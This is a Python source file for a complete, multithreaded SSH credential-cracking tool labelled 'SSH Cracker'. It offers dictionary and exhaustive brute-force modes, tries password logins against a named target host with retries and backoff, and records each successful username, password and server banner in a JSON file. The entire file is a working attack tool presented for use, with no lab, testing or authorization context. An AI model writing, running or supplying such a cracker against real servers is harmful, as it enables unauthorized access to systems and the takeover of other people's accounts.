import os 
import sys
import time
import json
import string 
import socket
import logging
import paramiko
import argparse
import datetime
import threading
import itertools
from queue import Queue
from colorama import init, Fore  # Not useful in non-Windows OS
from contextlib import contextmanager

init() # initiate colorama

logging.getLogger("paramiko").setLevel(logging.CRITICAL) # don't skip any error

json_lock = threading.Lock()

stats = {
	'attempts': 0,
	'success': 0,
	'lock': threading.Lock()
} # contains global data

@contextmanager
def suppress_stderr():
	original_stderr = sys.stderr 
	sys.stderr = open(os.devnull, 'w')
	try:
		yield
	finally:
		sys.stderr.close()
		sys.stderr = original_stderr

def is_ssh_open(hostname, username, password, port, timeout, retries, stop_event):
	client = paramiko.SSHClient()
	client.set_missing_host_key_policy(paramiko.AutoAddPolicy()) # automatically manages the new fingerprinting

	for attempt in range(retries):
		if stop_event.is_set():
			return (False, None)

		try:
			with suppress_stderr():
				client.connect(hostname=hostname, port=port, username=username, password=password, timeout=timeout)
				banner = None
				try:
					transport = client.get_transport() # 'Transport' object associated with the established SSH connection
					if transport:
						banner = transport.remote_version # identification string sent by the remote server
				except:
					banner = "unknown"
			client.close()
			return (True, banner)
		except paramiko.AuthenticationException:
			return (False, None)
		except (socket.error, paramiko.SSHException) as e:
			if attempt < retries - 1:
				if stop_event.is_set():
					return (False, None)
				wait_time = 2 ** attempt # Exponential backoff
				time.sleep(wait_time)
				continue
			return (False, None)
		except Exception as e:
			print(f"{Fore.RED}Unexpected error in is_ssh_open(): {e}{Fore.RESET}")
			return (False, None)

def load_lines(filepath):
    try:
        with open(filepath, 'r', encoding='latin-1', errors='ignore') as f:
            for line in f:
                line = line.strip()
                if line:
                    yield line
    except FileNotFoundError:
        print(f"{Fore.RED}File not found: {filepath}{Fore.RESET}")
    except Exception as e:
        print(f"{Fore.RED}Unexpected error in load_lines(): {e}{Fore.RESET}")

def generate_passwords(min_length, max_length, lowercase, uppercase, digits, symbols):
    charset = ''
    if lowercase:
        charset += string.ascii_lowercase
    if uppercase:
        charset += string.ascii_uppercase
    if digits:
        charset += string.digits
    if symbols:
        charset += string.punctuation

    if not charset:
        print(f"{Fore.YELLOW}Defaulting to lowercase{Fore.RESET}")
        charset = string.ascii_lowercase

    print(f"{Fore.CYAN}Charset set: {charset[:20]}{'...' if len(charset) > 20 else ''}")
    print(f"Length range: {min_length}-{max_length}{Fore.RESET}")

    total = sum(len(charset) ** length for length in range(min_length, max_length + 1))
    print(f"{Fore.YELLOW}Total combinations: {total:,}{Fore.RESET}")

    for length in range(min_length, max_length + 1):
        for combi in itertools.product(charset, repeat=length):
            yield ''.join(combi)

def save_credential(hostname, port, username, password, banner, output_file):
	with json_lock:
		try:
			if os.path.exists(output_file):
				with open(output_file, 'r') as f:
					try:
						root_data = json.load(f)
					except json.JSONDecodeError:
						root_data = {"targets": []}
			else:
				root_data = {"targets": []}

			target_key = f"{hostname}:{port}"
			target_entry = None 
			for entry in root_data["targets"]:
				if entry.get("target") == target_key:
					target_entry = entry # update if already there
					break
			
			if target_entry is None:
				target_entry = {
					"target": target_key,
					"timestamp": datetime.datetime.now(datetime.UTC).isoformat() + "Z",
					"banner": banner or "unknown",
					"credentials": []
				}
				root_data["targets"].append(target_entry)

			if banner:
				target_entry["banner"] = banner 
    
			credential_found = False
			for cred in target_entry["credentials"]:
				if cred["username"] == username:
					cred["password"] = password
					cred["timestamp"] = datetime.datetime.now(datetime.UTC).isoformat() + "Z"
					credential_found = True
					break
            
			if not credential_found:
				target_entry["credentials"].append({
					"username": username,
           			"password": password,
           			"timestamp": datetime.datetime.now(datetime.UTC).isoformat() + "Z"
            	}) 

			with open(output_file, 'w') as f:
				json.dump(root_data, f, indent=2)

		except Exception as e:
			print(f"{Fore.RED}Unexpected error in save_credential(): {e}{Fore.RESET}")

def worker(q, hostname, port, timeout, retries, output_file, stop_on_success, stop_event):
	while not stop_event.is_set():
		try:
			item = q.get(timeout=1)
		except:
			continue

		if item is None:
			q.task_done()
			break
		username, password = item

		with stats['lock']:
			stats['attempts'] += 1
			current = stats['attempts']

		success, banner = is_ssh_open(hostname, username, password, port, timeout, retries, stop_event)
		if success:
			with stats['lock']:
				stats['success'] += 1
			print(f"\n{Fore.GREEN}SUCCESS: {username}:{password} | Banner: {banner}{Fore.RESET}")
			save_credential(hostname, port, username, password, banner, output_file)

			if stop_on_success:
				stop_event.set()
		else:
			if not stop_event.is_set():
				display_pass = password[:20] + ('...' if len(password) > 20 else '')	
				print(f"{Fore.BLUE}[{current}] {username}:{display_pass}{Fore.RESET}", end='\r')

		q.task_done()

def credential_feeder(q, usernames, passwords, max_size, stop_event):
	for username in list(usernames):
		password_iterator = passwords() if callable(passwords) else iter(passwords)
		for password in password_iterator:
			if stop_event.is_set():
				return
			while q.qsize() > max_size:
				if stop_event.is_set():
					return
				time.sleep(0.1) # sleep to avoid over-filling the memory
			q.put((username, password))

def run_attack(hostname, port, usernames, passwords, threads, timeout, retries, output_file, stop_on_success):
	print(f"{Fore.CYAN}Starting with {threads} threads...{Fore.RESET}")

	stop_event = threading.Event()
	q = Queue()
	workers = []

	for _ in range(threads):
		t = threading.Thread(target=worker, args=(q, hostname, port, timeout, retries, output_file, stop_on_success, stop_event))
		t.daemon = True
		t.start()
		workers.append(t)

	feeder = threading.Thread(target=credential_feeder, args=(q, usernames, passwords, 10000, stop_event))
	feeder.daemon = True
	feeder.start()

	start = time.time()
	try:
		while not stop_event.is_set():
			if not feeder.is_alive() and q.unfinished_tasks == 0:
				break
			time.sleep(0.2)
	except KeyboardInterrupt:
		print(f"\n{Fore.RED}Interrupted! Exiting.{Fore.RESET}")
		stop_event.set()
		sys.exit(0)
	finally:
		stop_event.set()
		elapsed = time.time() - start
		print(f"\n{Fore.YELLOW}Attempts: {stats['attempts']} | Success: {stats['success']} | Time: {elapsed:.2f}s | Rate: {stats['attempts']/elapsed:.2f}/s{Fore.RESET}")

def main():
	parser = argparse.ArgumentParser(description="SSH Cracker", formatter_class=argparse.RawDescriptionHelpFormatter)
	subparsers = parser.add_subparsers(dest='mode', required=True, help="Attack mode")
	common_args = [
        (['host'], {'help': 'Target hostname/IP'}),
        (['-u', '--username'], {'help': 'Single username'}),
        (['-U', '--userlist'], {'help': 'Username list file'}),
        (['-p', '--port'], {'type': int, 'default': 22}),
        (['-t', '--threads'], {'type': int, 'default': 10}),
        (['--timeout'], {'type': int, 'default': 5}),
        (['--retries'], {'type': int, 'default': 3}),
        (['-o', '--output'], {'default': 'cracked.json'}),
        (['--stop-on-success'], {'action': 'store_true'}),
    ] # common arguments 

	dict_parser = subparsers.add_parser('dictionary', help="Dictionary attack using wordlist")
	for args_list, kwargs in common_args:
		dict_parser.add_argument(*args_list, **kwargs)
	dict_parser.add_argument('-P', '--passlist', required=True)

	brute_parser = subparsers.add_parser('brute-force', help='Brute-force attack with generate passwords')
	for args_list, kwargs in common_args:
		brute_parser.add_argument(*args_list, **kwargs)
	brute_parser.add_argument('--min-length', type=int, required=True)
	brute_parser.add_argument('--max-length', type=int, required=True)
	brute_parser.add_argument('--lowercase', action='store_true', default=True)
	brute_parser.add_argument('--uppercase', action='store_true')
	brute_parser.add_argument('--digits', action='store_true')
	brute_parser.add_argument('--symbols', action='store_true')

	args = parser.parse_args()

	print(f"{Fore.YELLOW}{'='*60}")
	print(f"SSH CRACKER - BRUTE FORCE")
	print(f"{'='*60}")
	print()
	print(f"Target: {args.host}:{args.port}{Fore.RESET}")

	usernames = [args.username] if args.username else load_lines(args.userlist) if args.userlist else None 
	if not usernames:
		print(f"{Fore.RED}Provide --username or --userlist{Fore.RESET}")
		return

	if args.mode == 'dictionary':
		passwords = lambda: load_lines(args.passlist)
	else:
		if args.min_length < 1 or args.max_length < args.min_length:
			print(f"{Fore.RED}Invalid length range{Fore.RESET}")
			return 
		passwords = lambda: generate_passwords(args.min_length, args.max_length, args.lowercase, args.uppercase, args.digits, args.symbols)
	
	run_attack(args.host, args.port, usernames, passwords, args.threads, args.timeout, args.retries, args.output, args.stop_on_success)
	
if __name__ == "__main__":
	try:
		main()
	except KeyboardInterrupt:
		pass
	except Exception as e:
		print(f"\n{Fore.RED}Fatal error: {e}{Fore.RESET}")
		sys.exit(0)

